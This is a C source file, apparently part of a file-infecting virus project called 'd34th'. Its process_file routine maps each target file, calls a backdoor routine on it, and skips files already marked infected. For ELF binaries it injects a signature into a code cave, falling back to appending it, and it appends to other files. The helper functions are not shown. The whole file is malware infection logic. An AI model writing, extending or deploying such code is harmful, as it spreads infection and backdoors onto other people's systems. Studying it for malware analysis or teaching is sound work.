#include "d34th.h"

#include <stddef.h> // NULL
#include <string.h> // memmem()

bool has_signature(t_file *file)
{
	if (file->size < SIGNATURE_SIZE)
		return (false);

	return (memmem(file->map, file->size, SIGNATURE, SIGNATURE_SIZE)
	        != NULL);
}

static void try_generic_append(t_file *file)
{
	if (sign_generic_append(file) == 0)
		LOG("[+] Signature appended\n");
	else
		LOG("[!] Failed to append signature\n");
}

void process_file(t_d34th *ctx, const char *path)
{
	t_file file;

	LOG("[*] Processing file '%s'\n", path);

	if (file_open(&file, path)) {
		LOG("[!] Failed to open file '%s'\n", path);
		return ;
	}
	if (file_map(&file)) {
		LOG("[!] Failed to map file '%s'\n", path);
		file_close(&file);
		return ;
	}

	backdoor_run(ctx, &file);

	if (is_infected(&file))
		LOG("[=] File already infected, skipped\n");
	else if (is_valid_elf(&file)) {
		LOG("[+] Valid ELF file detected\n");
		if (process_elf(&file)) {
			LOG("[*] No suitable code cave found, "
			    "falling back to generic append\n");
			try_generic_append(&file);
		} else
			LOG("[+] Signature injected into code cave\n");
	} else {
		LOG("[=] Non-ELF file, using generic append\n");
		try_generic_append(&file);
	}

	file_unmap(&file);
	file_close(&file);
}
